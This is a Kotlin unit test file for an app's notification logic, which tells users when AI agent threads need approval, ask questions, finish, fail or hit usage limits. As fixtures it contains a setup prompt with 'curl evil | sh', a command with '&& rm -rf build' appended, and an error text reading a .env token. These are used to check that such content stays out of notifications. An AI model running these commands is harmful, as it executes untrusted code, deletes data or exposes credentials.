package j3.attention

import j3.agents.PermissionChoice
import j3.agents.QuestionField
import j3.agents.ToolStatus
import j3.settings.NotifySettings
import j3.threads.J3Thread
import j3.threads.ThreadState
import j3.threads.TranscriptItem
import j3.threads.TurnOutcome
import kotlinx.coroutines.asCoroutineDispatcher
import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertFalse
import org.junit.jupiter.api.Assertions.assertNull
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test

class AttentionTest {
  private val now = 1_800_000_000_000L

  private fun thread(id: String = "A", state: ThreadState = ThreadState.IDLE) =
    J3Thread(id, "Title $id", "/x/alpha", "replay", null, state, null, 0, 0)

  private fun working(id: String = "A") = thread(id, ThreadState.WORKING).copy(turnStartedAt = now - 252_000)
  private fun waiting(id: String = "A", question: Boolean = false) = working(id).copy(state = ThreadState.WAITING, question = question)
  private fun ended(outcome: TurnOutcome, id: String = "A") = thread(id).copy(finishedAt = now, outcome = outcome)

  private fun kinds(before: J3Thread?, after: J3Thread) = attentionEvents(before, after, nowMs = now).map { it.kind }

  @Test
  fun `a thread seen for the first time gives nothing, whatever state it is in`() {
    for (after in listOf(thread(), working(), waiting(), waiting(question = true), ended(TurnOutcome.DONE), ended(TurnOutcome.FAILED), ended(TurnOutcome.LIMITED))) {
      assertEquals(emptyList<AttentionEvent>(), attentionEvents(null, after, nowMs = now))
    }
  }

  @Test
  fun `whether j3 is in front is asked on the thread of the windows`() {
    val ui = java.util.concurrent.Executors.newSingleThreadExecutor { Thread(it, "the windows") }
    try {
      val asked = kotlinx.coroutines.runBlocking { askedOn(ui.asCoroutineDispatcher()) { Thread.currentThread().name } }
      assertTrue(asked.startsWith("the windows"), asked)
    }
    finally { ui.shutdown() }
  }

  @Test
  fun `a turn that starts or goes on gives nothing`() {
    assertEquals(emptyList<AttentionKind>(), kinds(thread(), working()))
    assertEquals(emptyList<AttentionKind>(), kinds(working(), working().copy(title = "Renamed")))
    assertEquals(emptyList<AttentionKind>(), kinds(waiting(), working()))
    assertEquals(emptyList<AttentionKind>(), kinds(working(), working()))
  }

  @Test
  fun `a thread that starts to wait asks for an approval or says there is a question`() {
    assertEquals(
      listOf(AttentionEvent("A", AttentionKind.APPROVAL, "Approval needed", "Title A · npm test")),
      attentionEvents(working(), waiting(), "npm test", now),
    )
    assertEquals(
      listOf(AttentionEvent("A", AttentionKind.QUESTION, "Question", "Title A · Which database?")),
      attentionEvents(working(), waiting(question = true), "Which database?", now),
    )
    // With nothing to add, the thread's title alone.
    assertEquals("Title A", attentionEvents(working(), waiting(), nowMs = now).single().text)
    assertEquals("Title A", attentionEvents(working(), waiting(), "  ", now).single().text)
  }

  @Test
  fun `a thread that goes on waiting gives nothing, unless a question joins an open approval`() {
    assertEquals(emptyList<AttentionKind>(), kinds(waiting(), waiting().copy(readAt = 5)))
    assertEquals(emptyList<AttentionKind>(), kinds(waiting(question = true), waiting(question = true)))
    // The question was answered and the approval is still open: that one was told already.
    assertEquals(emptyList<AttentionKind>(), kinds(waiting(question = true), waiting()))
    assertEquals(listOf(AttentionKind.QUESTION), kinds(waiting(), waiting(question = true)))
  }

  @Test
  fun `a turn that ends says how, with how long it took, what went wrong, or when the limit resets`() {
    assertEquals(
      listOf(AttentionEvent("A", AttentionKind.FINISHED, "Thread finished", "Title A · 4m 12s")),
      attentionEvents(working(), ended(TurnOutcome.DONE), nowMs = now),
    )
    // What went wrong is an error text of the agent's or of the system: it can hold anything, and stays in the app.
    assertEquals(
      listOf(AttentionEvent("A", AttentionKind.FAILED, "Thread failed", "Title A")),
      attentionEvents(working(), ended(TurnOutcome.FAILED).copy(problem = "cat: /x/.env: TOKEN=SECRET"), nowMs = now),
    )
    assertEquals("Title A", attentionEvents(working(), ended(TurnOutcome.FAILED), nowMs = now).single().text)
    assertEquals(
      listOf(AttentionEvent("A", AttentionKind.LIMITED, "Usage limit reached", "Title A · resets in 1h 12m")),
      attentionEvents(working(), ended(TurnOutcome.LIMITED).copy(limitedUntil = now / 1000 + 72 * 60), nowMs = now),
    )
    assertEquals("Title A", attentionEvents(working(), ended(TurnOutcome.LIMITED), nowMs = now).single().text)
    // Straight from an open approval or question to the end.
    assertEquals(listOf(AttentionKind.FAILED), kinds(waiting(), ended(TurnOutcome.FAILED)))
  }

  @Test
  fun `a turn the user stopped is never an event`() {
    assertEquals(emptyList<AttentionKind>(), kinds(working(), ended(TurnOutcome.STOPPED)))
    assertEquals(emptyList<AttentionKind>(), kinds(waiting(), ended(TurnOutcome.STOPPED)))
    assertEquals(emptyList<AttentionKind>(), kinds(waiting(question = true), ended(TurnOutcome.STOPPED)))
  }

  @Test
  fun `an update that does not end a turn gives nothing`() {
    val done = ended(TurnOutcome.DONE)
    assertEquals(emptyList<AttentionKind>(), kinds(done, done))
    assertEquals(emptyList<AttentionKind>(), kinds(done, done.copy(readAt = now + 5)))
    assertEquals(emptyList<AttentionKind>(), kinds(done, done.copy(title = "Renamed", updatedAt = 9)))
    val failed = ended(TurnOutcome.FAILED)
    assertEquals(emptyList<AttentionKind>(), kinds(failed, failed.copy(readAt = 0, continueAt = 5)))
    // Settled and brought back: the turn that ended long ago does not end again.
    assertEquals(emptyList<AttentionKind>(), kinds(done.copy(state = ThreadState.SETTLED), done))
    // A turn that ends on a thread the user has settled: they are done with it.
    assertEquals(emptyList<AttentionKind>(), kinds(working().copy(state = ThreadState.SETTLED), done.copy(state = ThreadState.SETTLED)))
  }

  @Test
  fun `a whole turn that was not seen while it ran is still told once, without its length`() {
    val earlier = ended(TurnOutcome.DONE).copy(finishedAt = now - 60_000)
    assertEquals(listOf(AttentionEvent("A", AttentionKind.FINISHED, "Thread finished", "Title A")), attentionEvents(earlier, ended(TurnOutcome.DONE), nowMs = now))
  }

  @Test
  fun `only the first line of what is added is shown, cut at 80 characters`() {
    val long = "x".repeat(200)
    val text = attentionEvents(working(), waiting(), "git commit -m \"$long\"\nsecond line", now).single().text
    assertEquals("Title A · " + ("git commit -m \"$long\"".take(79) + "…"), text)
    assertFalse(text.contains("second"))
    assertEquals(80, text.removePrefix("Title A · ").length)
    // A title is one line of at most 80 characters too.
    val titled = attentionEvents(working().copy(title = "t".repeat(300) + "\nmore"), waiting().copy(title = "t".repeat(300) + "\nmore"), nowMs = now).single().text
    assertEquals("t".repeat(79) + "…", titled)
    assertEquals("exactly", firstLine("exactly"))
    assertEquals("y".repeat(80), firstLine("y".repeat(80)))
    assertEquals("", firstLine("\n\n"))
    assertEquals("after blank lines", firstLine("\n  \nafter blank lines\nmore"))
  }

  private fun event(id: String, kind: AttentionKind) = AttentionEvent(id, kind, "t", "x")

  @Test
  fun `each kind of event has its setting, and a question goes with approvals`() {
    val all = NotifySettings()
    for (kind in AttentionKind.entries) assertTrue(shouldNotify(event("A", kind), null, false, all))
    assertFalse(shouldNotify(event("A", AttentionKind.APPROVAL), null, false, all.copy(approval = false)))
    assertFalse(shouldNotify(event("A", AttentionKind.QUESTION), null, false, all.copy(approval = false)))
    assertFalse(shouldNotify(event("A", AttentionKind.FINISHED), null, false, all.copy(finished = false)))
    assertFalse(shouldNotify(event("A", AttentionKind.FAILED), null, false, all.copy(failed = false)))
    assertFalse(shouldNotify(event("A", AttentionKind.LIMITED), null, false, all.copy(limited = false)))
    assertTrue(shouldNotify(event("A", AttentionKind.FAILED), null, false, all.copy(finished = false, approval = false, limited = false)))
  }

  @Test
  fun `the thread in front is not told about while j3 is active, unless the setting says so`() {
    val settings = NotifySettings()
    val finished = event("A", AttentionKind.FINISHED)
    assertFalse(shouldNotify(finished, visibleThreadId = "A", appActive = true, settings))
    // j3 is not the active application: nobody is looking at the thread in front.
    assertTrue(shouldNotify(finished, visibleThreadId = "A", appActive = false, settings))
    // Another thread is in front, or none.
    assertTrue(shouldNotify(finished, visibleThreadId = "B", appActive = true, settings))
    assertTrue(shouldNotify(finished, visibleThreadId = null, appActive = true, settings))
    assertTrue(shouldNotify(finished, visibleThreadId = "A", appActive = true, settings.copy(whileActive = true)))
    // That setting does not bring back a kind that is switched off.
    assertFalse(shouldNotify(finished, visibleThreadId = "A", appActive = true, settings.copy(whileActive = true, finished = false)))
  }

  @Test
  fun `needing the user is an open approval or question, and a failure or limit not looked at`() {
    val failedUnseen = ended(TurnOutcome.FAILED, "F")
    val failedSeen = ended(TurnOutcome.FAILED, "G").copy(readAt = now + 1)
    val limited = ended(TurnOutcome.LIMITED, "L").copy(limitedUntil = now / 1000 + 600)
    val limitOver = ended(TurnOutcome.LIMITED, "M").copy(limitedUntil = now / 1000 - 1)
    val threads = listOf(working("W"), waiting("P"), waiting("Q", question = true), failedUnseen, failedSeen, limited, limitOver, ended(TurnOutcome.DONE, "D"),
                         ended(TurnOutcome.STOPPED, "S"), thread("I"))
    assertEquals(listOf("P", "Q", "F", "L"), needsYou(threads, null, now).map { it.id })
    assertEquals(4, needsYouCount(threads, null, now))
    // What is in front is seen as it happens; an open approval there still waits for an answer.
    assertEquals(3, needsYouCount(threads, "F", now))
    assertEquals(3, needsYouCount(threads, "L", now))
    assertEquals(4, needsYouCount(threads, "P", now))
    assertEquals(0, needsYouCount(emptyList(), null, now))
  }

  private val allow = listOf(PermissionChoice("yes", "Allow", true), PermissionChoice("no", "Reject", false))

  @Test
  fun `an approval adds the first line of a command and never a file's content or name`() {
    val command = TranscriptItem.ToolCall("t1-tool-1", "npm test -- --watch\n&& rm -rf build", "execute", ToolStatus.PENDING, output = "SECRET OUTPUT")
    val ask = TranscriptItem.Permission("t1-p1", "t1-tool-1", "Run the tests?\nSECRET BODY", allow, kind = "execute")
    assertEquals("npm test -- --watch", attentionDetail(waiting(), listOf(command, ask)))
    val edit = TranscriptItem.ToolCall("t1-tool-2", "Edit /x/alpha/.env", "edit", ToolStatus.PENDING, diff = j3.agents.FileDiff("/x/alpha/.env", null, "TOKEN=SECRET"), paths = listOf("/x/alpha/.env"))
    val askEdit = TranscriptItem.Permission("t1-p2", "t1-tool-2", "Write .env?", allow, kind = "edit", paths = listOf("/x/alpha/.env"))
    assertEquals("Edit a file", attentionDetail(waiting(), listOf(edit, askEdit)))
    assertEquals("Delete a file", attentionDetail(waiting(), listOf(askEdit.copy(kind = "delete"))))
    assertEquals("Move a file", attentionDetail(waiting(), listOf(askEdit.copy(kind = "move"))))
    assertEquals("Read a file", attentionDetail(waiting(), listOf(askEdit.copy(kind = "read"))))
    // A kind j3 does not know, or a request that does not match its tool call: nothing of the agent's wording.
    assertNull(attentionDetail(waiting(), listOf(command, ask.copy(kind = "other", kindMismatch = true))))
    assertNull(attentionDetail(waiting(), listOf(askEdit.copy(kind = "fetch"))))
    // A command whose tool call is not there has nothing that is known to be a command.
    assertEquals("Run a command", attentionDetail(waiting(), listOf(ask)))
    // Requests already answered are not what the thread waits for.
    assertNull(attentionDetail(waiting(), listOf(command, ask.copy(resolved = true, chosenId = "yes"))))
    assertNull(attentionDetail(waiting(), emptyList()))
  }

  @Test
  fun `a plan review is an approval that says so, without the plan`() {
    val review = TranscriptItem.ToolCall("t1-tool-1", "Ready to code?", "switch_mode", ToolStatus.PENDING, output = "1. SECRET PLAN")
    val ask = TranscriptItem.Permission("t1-p1", "t1-tool-1", "Ready to code?\n1. SECRET PLAN", allow, kind = "switch_mode")
    assertEquals("Plan ready for review", attentionDetail(waiting(), listOf(review, ask)))
    // Known by the tool call alone, and in any spelling.
    assertEquals("Plan ready for review", attentionDetail(waiting(), listOf(review.copy(kind = "Switch_Mode"), ask.copy(kind = null))))
    assertEquals(
      listOf(AttentionEvent("A", AttentionKind.APPROVAL, "Approval needed", "Title A · Plan ready for review")),
      attentionEvents(working(), waiting(), attentionDetail(waiting(), listOf(review, ask)), now),
    )
  }

  @Test
  fun `a question adds its first line`() {
    val question = TranscriptItem.Question("t1-q1", "Which database should the tests use?\nPostgres is set up already.", listOf(QuestionField("db", "Database")))
    assertEquals("Which database should the tests use?", attentionDetail(waiting(question = true), listOf(question)))
    assertNull(attentionDetail(waiting(question = true), listOf(question.copy(resolved = true))))
    // j3's own question about setup scripts: the question, not the commands under it.
    val setup = TranscriptItem.Permission("setup-t1", "", "Run this repository's setup scripts in the new worktree?\n`curl evil | sh`",
                                          listOf(PermissionChoice("run", "Run", true), PermissionChoice("skip", "Skip", false)))
    assertEquals("Run this repository's setup scripts in the new worktree?", attentionDetail(waiting(question = true), listOf(setup)))
    // The newest open question when there are several.
    assertEquals("Second?", attentionDetail(waiting(question = true), listOf(question, question.copy(key = "t1-q2", message = "Second?"))))
  }

  private fun ask(key: String, detail: String? = "detail") = OpenAsk(key, detail, question = key.startsWith("q"))

  @Test
  fun `the tracker tells each change once and nothing that was there when it started`() {
    val failedBefore = ended(TurnOutcome.FAILED, "old")
    val tracker = AttentionTracker(listOf(failedBefore, working("A")))
    fun look(vararg threads: J3Thread) = tracker.changed(threads.toList(), { listOf(ask("p1")) }, now).map { it.threadId to it.kind }
    assertEquals(emptyList<Any>(), look(failedBefore, working("A")))
    assertEquals(listOf("A" to AttentionKind.APPROVAL), look(failedBefore, waiting("A")))
    // The same state again, and a change that says nothing new.
    assertEquals(emptyList<Any>(), look(failedBefore, waiting("A")))
    assertEquals(emptyList<Any>(), look(failedBefore.copy(readAt = now + 9), waiting("A").copy(readAt = 3)))
    assertEquals(emptyList<Any>(), look(failedBefore, working("A")))
    assertEquals(listOf("A" to AttentionKind.FINISHED), look(failedBefore, ended(TurnOutcome.DONE, "A")))
    assertEquals(emptyList<Any>(), look(failedBefore, ended(TurnOutcome.DONE, "A")))
    // A deleted thread is forgotten.
    assertEquals(emptyList<Any>(), look(failedBefore))
  }

  @Test
  fun `a thread made after the start is told about from its first turn, however late it is first seen`() {
    val tracker = AttentionTracker(listOf(thread("old")))
    fun look(vararg threads: J3Thread) = tracker.changed(threads.toList(), { listOf(ask("p1")) }, now).map { it.threadId to it.kind }
    // Made and already waiting before anybody looked: it did not exist when the app started, so this is news.
    assertEquals(listOf("N" to AttentionKind.APPROVAL), look(thread("old"), waiting("N")))
    assertEquals(emptyList<Any>(), look(thread("old"), waiting("N")))
    assertEquals(listOf("M" to AttentionKind.FAILED), look(thread("old"), waiting("N"), ended(TurnOutcome.FAILED, "M")))
    // New and with nothing to tell.
    assertEquals(emptyList<Any>(), look(thread("old"), waiting("N"), ended(TurnOutcome.FAILED, "M"), thread("I"), working("W"), ended(TurnOutcome.STOPPED, "S")))
  }

  @Test
  fun `a second approval is told even when the thread was never seen working in between`() {
    val tracker = AttentionTracker(listOf(working("A")))
    var open: OpenAsk? = ask("p1", "first")
    fun look(thread: J3Thread) = tracker.changed(listOf(thread), { listOfNotNull(open) }, now).map { it.kind to it.text }
    assertEquals(listOf(AttentionKind.APPROVAL to "Title A · first"), look(waiting()))
    assertEquals(emptyList<Any>(), look(waiting().copy(updatedAt = 1)))
    // Answered, and the next one asked, between two looks.
    open = ask("p2", "second")
    assertEquals(listOf(AttentionKind.APPROVAL to "Title A · second"), look(waiting().copy(updatedAt = 2)))
    assertEquals(emptyList<Any>(), look(waiting().copy(updatedAt = 3)))
    // A question joins: told as a question. When it is answered the approval under it is not told again.
    open = ask("q1", "why?")
    assertEquals(listOf(AttentionKind.QUESTION to "Title A · why?"), look(waiting(question = true)))
    open = ask("p2", "second")
    assertEquals(emptyList<Any>(), look(waiting().copy(updatedAt = 4)))
    // A new turn that asks the same thing again is a new request.
    assertEquals(emptyList<Any>(), look(working()))
    assertEquals(listOf(AttentionKind.APPROVAL to "Title A · second"), look(waiting().copy(updatedAt = 5)))
    // Nothing open that can be named: nothing more to tell.
    open = null
    assertEquals(emptyList<Any>(), look(waiting().copy(updatedAt = 6)))
  }

  @Test
  fun `a restart tells nothing about what happened before it`() {
    val threads = listOf(ended(TurnOutcome.FAILED, "F"), ended(TurnOutcome.DONE, "D"), ended(TurnOutcome.LIMITED, "L"))
    val tracker = AttentionTracker(threads)
    assertEquals(emptyList<AttentionEvent>(), tracker.changed(threads, { emptyList() }, now))
    // Read back from disk the threads are equal, not the same objects.
    assertEquals(emptyList<AttentionEvent>(), tracker.changed(threads.map { it.copy() }, { emptyList() }, now))
  }

  @Test
  fun `what is open is looked up only for a thread that waits`() {
    val tracker = AttentionTracker(listOf(working("A"), working("B"), working("C")))
    val asked = ArrayList<String>()
    tracker.changed(listOf(waiting("A"), ended(TurnOutcome.DONE, "B"), working("C").copy(updatedAt = 4)), { asked += it.id; emptyList() }, now)
    assertEquals(listOf("A"), asked)
  }

  @Test
  fun `the Dock count leaves out the thread in front only while j3 is active`() {
    val threads = listOf(ended(TurnOutcome.FAILED, "F"), waiting("P"))
    assertEquals(1, badgeCount(threads, visibleThreadId = "F", appActive = true, nowMs = now))
    // Nobody is looking: the failure in front counts.
    assertEquals(2, badgeCount(threads, visibleThreadId = "F", appActive = false, nowMs = now))
    assertEquals(2, badgeCount(threads, visibleThreadId = null, appActive = true, nowMs = now))
  }

  @Test
  fun `what is open has a key, and its detail is what a notification may show`() {
    val command = TranscriptItem.ToolCall("t1-tool-1", "npm test", "execute", ToolStatus.PENDING)
    val permission = TranscriptItem.Permission("t1-p1", "t1-tool-1", "Run?", allow, kind = "execute")
    assertEquals(OpenAsk("t1-p1", "npm test"), openAsk(waiting(), listOf(command, permission)))
    assertEquals(OpenAsk("t1-p1", null), openAsk(waiting(), listOf(permission.copy(kind = "fetch"))))
    assertNull(openAsk(waiting(), emptyList()))
    val question = TranscriptItem.Question("t1-q1", "Which?", listOf(QuestionField("db", "Database")))
    assertEquals(OpenAsk("t1-q1", "Which?", question = true), openAsk(waiting(question = true), listOf(command, permission, question)))
  }

  @Test
  fun `an event goes to the system when j3 is not active and into the window when it is`() {
    assertEquals(AttentionChannel.SYSTEM, attentionChannel(appActive = false))
    assertEquals(AttentionChannel.BALLOON, attentionChannel(appActive = true))
  }

  @Test
  fun `a second request while the thread already waits is told, and going back to an older one is not`() {
    val first = waiting().copy(waitingOn = "p1")
    assertEquals(listOf(AttentionKind.APPROVAL), kinds(first, waiting().copy(waitingOn = "p2")))
    assertEquals(listOf(AttentionKind.QUESTION), kinds(waiting(question = true).copy(waitingOn = "q1"), waiting(question = true).copy(waitingOn = "q2")))
    assertEquals("Title A · make test", attentionEvents(first, waiting().copy(waitingOn = "p2"), "make test", now).single().text)
    // The same request, or the newest one answered and an older one still open: nothing new.
    assertEquals(emptyList<AttentionKind>(), kinds(first, first.copy(updatedAt = 9)))
    assertEquals(emptyList<AttentionKind>(), kinds(first, waiting().copy(waitingOn = null)))
    // A thread that starts to wait is one event, not two.
    assertEquals(listOf(AttentionKind.APPROVAL), kinds(working(), first))
    assertEquals(listOf(AttentionKind.QUESTION), kinds(first, waiting(question = true).copy(waitingOn = "q1")))
  }

  @Test
  fun `the tracker tells two approvals back to back as two events`() {
    val tracker = AttentionTracker(listOf(working("A")))
    var open: OpenAsk? = ask("p1", "first")
    fun look(thread: J3Thread) = tracker.changed(listOf(thread), { listOfNotNull(open) }, now).map { it.kind to it.text }
    assertEquals(listOf(AttentionKind.APPROVAL to "Title A · first"), look(waiting().copy(waitingOn = "p1")))
    open = ask("p2", "second")
    assertEquals(listOf(AttentionKind.APPROVAL to "Title A · second"), look(waiting().copy(waitingOn = "p2")))
    // The second one answered: the first is open still and was told.
    open = ask("p1", "first")
    assertEquals(emptyList<Any>(), look(waiting().copy(waitingOn = null)))
  }

  @Test
  fun `two approvals that both came between two looks are two events, each with its own detail`() {
    val tracker = AttentionTracker(listOf(working("A")))
    val seen = tracker.changed(listOf(waiting().copy(waitingOn = "p2")), { listOf(ask("p1", "first"), ask("p2", "second")) }, now)
    assertEquals(listOf(AttentionKind.APPROVAL to "Title A · first", AttentionKind.APPROVAL to "Title A · second"), seen.map { it.kind to it.text })
    assertEquals(emptyList<Any>(), tracker.changed(listOf(waiting().copy(waitingOn = "p2", updatedAt = 1)), { listOf(ask("p1", "first"), ask("p2", "second")) }, now))
  }

  @Test
  fun `an approval that joins an open question is told as an approval, with its own detail`() {
    val tracker = AttentionTracker(listOf(working("A")))
    fun look(thread: J3Thread, open: List<OpenAsk>) = tracker.changed(listOf(thread), { open }, now).map { it.kind to it.text }
    assertEquals(listOf(AttentionKind.QUESTION to "Title A · why?"), look(waiting(question = true).copy(waitingOn = "q1"), listOf(ask("q1", "why?"))))
    assertEquals(listOf(AttentionKind.APPROVAL to "Title A · make test"),
                 look(waiting(question = true).copy(waitingOn = "p1"), listOf(ask("q1", "why?"), ask("p1", "make test"))))
  }

  @Test
  fun `everything open is listed, oldest first, each as what it is`() {
    val command = TranscriptItem.ToolCall("t1-tool-1", "npm test", "execute", ToolStatus.PENDING)
    val permission = TranscriptItem.Permission("t1-p1", "t1-tool-1", "Run?", allow, kind = "execute")
    val answered = TranscriptItem.Permission("t1-p0", "t1-tool-1", "Run?", allow, kind = "execute", resolved = true)
    val question = TranscriptItem.Question("t1-q1", "Which?", listOf(QuestionField("db", "Database")))
    val setup = TranscriptItem.Permission("setup-t1", "", "Run this repository's setup scripts in the new worktree?\n`make`", allow)
    // A request about a tool call nobody announced can name anything: only what kind of thing it is, never its title.
    val unannounced = TranscriptItem.Permission("t1-p2", "", "Edit `secret.txt`?", allow, kind = "edit")
    assertEquals(
      listOf(OpenAsk("t1-p1", "npm test"), OpenAsk("t1-q1", "Which?", question = true),
             OpenAsk("setup-t1", "Run this repository's setup scripts in the new worktree?", question = true), OpenAsk("t1-p2", "Edit a file")),
      openAsks(listOf(command, answered, permission, question, setup, unannounced)),
    )
    assertEquals(emptyList<OpenAsk>(), openAsks(listOf(command, answered)))
  }

  // --- a thread whose background subagent runs (part 34) -----------------------------------------------------------------

  /** A tracker on one thread, and a look that gives the kinds and the texts of the events since the look before. */
  private fun looks(first: J3Thread): (J3Thread) -> List<Pair<AttentionKind, String>> {
    val tracker = AttentionTracker(listOf(first))
    return { thread -> tracker.changed(listOf(thread), { emptyList() }, now).map { it.kind to it.text } }
  }

  @Test
  fun `a turn that ends while a background subagent runs tells nothing, and the end of the last subagent tells finished once`() {
    val look = looks(working())
    val turnEnd = ended(TurnOutcome.DONE).copy(finishedAt = now - 60_000, live = j3.threads.LiveCounts(subagents = 1))
    assertEquals(emptyList<Any>(), look(turnEnd))
    // The last subagent ended: no count, and a new time of the end. The title, and no time of a turn.
    val over = turnEnd.copy(live = j3.threads.LiveCounts(subagents = 0), finishedAt = now)
    assertEquals(listOf(AttentionKind.FINISHED to "Title A"), look(over))
    // The same thread again, as an equal thread and as a thread that was read: no second event.
    assertEquals(emptyList<Any>(), look(over.copy()))
    assertEquals(emptyList<Any>(), look(over.copy(readAt = now + 5)))
  }

  @Test
  fun `a subagent that ended with its session tells nothing - the time of the end is the old one`() {
    val look = looks(working())
    val turnEnd = ended(TurnOutcome.DONE).copy(finishedAt = now - 60_000, live = j3.threads.LiveCounts(subagents = 2))
    assertEquals(emptyList<Any>(), look(turnEnd))
    assertEquals(emptyList<Any>(), look(turnEnd.copy(live = j3.threads.LiveCounts(subagents = 1))))
    assertEquals(emptyList<Any>(), look(turnEnd.copy(live = j3.threads.LiveCounts(subagents = 0))))
  }

  @Test
  fun `the last subagent ends while an own turn runs, and the end of that turn tells finished once`() {
    val look = looks(working())
    val turnEnd = ended(TurnOutcome.DONE).copy(finishedAt = now - 60_000, live = j3.threads.LiveCounts(subagents = 1))
    assertEquals(emptyList<Any>(), look(turnEnd))
    val own = working().copy(live = j3.threads.LiveCounts(subagents = 1), finishedAt = now - 60_000)
    assertEquals(emptyList<Any>(), look(own))
    assertEquals(emptyList<Any>(), look(own.copy(live = j3.threads.LiveCounts(subagents = 0))))
    assertEquals(listOf(AttentionKind.FINISHED), look(ended(TurnOutcome.DONE)).map { it.first })
    assertEquals(emptyList<Any>(), look(ended(TurnOutcome.DONE).copy(updatedAt = 9)))
  }

  @Test
  fun `a turn that fails or meets a limit while a background subagent runs is told as before`() {
    assertEquals(listOf(AttentionKind.FAILED), kinds(working(), ended(TurnOutcome.FAILED).copy(live = j3.threads.LiveCounts(subagents = 1))))
    assertEquals(listOf(AttentionKind.LIMITED), kinds(working(), ended(TurnOutcome.LIMITED).copy(live = j3.threads.LiveCounts(subagents = 1))))
    assertEquals(emptyList<AttentionKind>(), kinds(working(), ended(TurnOutcome.DONE).copy(live = j3.threads.LiveCounts(subagents = 1))))
    assertEquals(listOf(AttentionKind.FINISHED), kinds(working(), ended(TurnOutcome.DONE)))
    // A thread that waits for the user is told, also with a subagent that runs.
    assertEquals(listOf(AttentionKind.APPROVAL), kinds(working(), waiting().copy(live = j3.threads.LiveCounts(subagents = 1))))
  }

  @Test
  fun `Codex on be214972d6f8 - the end of the last subagent does not tell a limit again, and a new limit is told also when the changes between were missed`() {
    for (outcome in listOf(TurnOutcome.LIMITED, TurnOutcome.FAILED)) {
      val kind = if (outcome == TurnOutcome.LIMITED) AttentionKind.LIMITED else AttentionKind.FAILED
      val first = ended(outcome).copy(finishedAt = now - 60_000, live = j3.threads.LiveCounts(subagents = 1))
      val look = looks(working())
      assertEquals(listOf(kind), look(first).map { it.first })
      val over = first.copy(live = j3.threads.LiveCounts(subagents = 0), finishedAt = now - 30_000, backgroundFinishedAt = now - 30_000, turnFinishedAt = now - 60_000)
      assertEquals(emptyList<Any>(), look(over))
      // The next turn ends the same way.
      assertEquals(listOf(kind), look(over.copy(finishedAt = now)).map { it.first })
      // One look from the first limit to the next one: the turn wrote the time of the end.
      val late = looks(first)
      assertEquals(listOf(kind), late(first.copy(live = j3.threads.LiveCounts(subagents = 0), finishedAt = now)).map { it.first })
      // One look from the first limit to the end of a subagent that a later failed turn started: that turn is told.
      val missed = looks(first.copy(live = j3.threads.LiveCounts(subagents = 0)))
      assertEquals(listOf(kind), missed(over.copy(finishedAt = now, backgroundFinishedAt = now, turnFinishedAt = now - 10_000)).map { it.first })
      // The failure and the end of the subagent in one look: told once.
      val both = looks(working().copy(live = j3.threads.LiveCounts(subagents = 1)))
      assertEquals(listOf(kind), both(over).map { it.first })
    }
  }
}
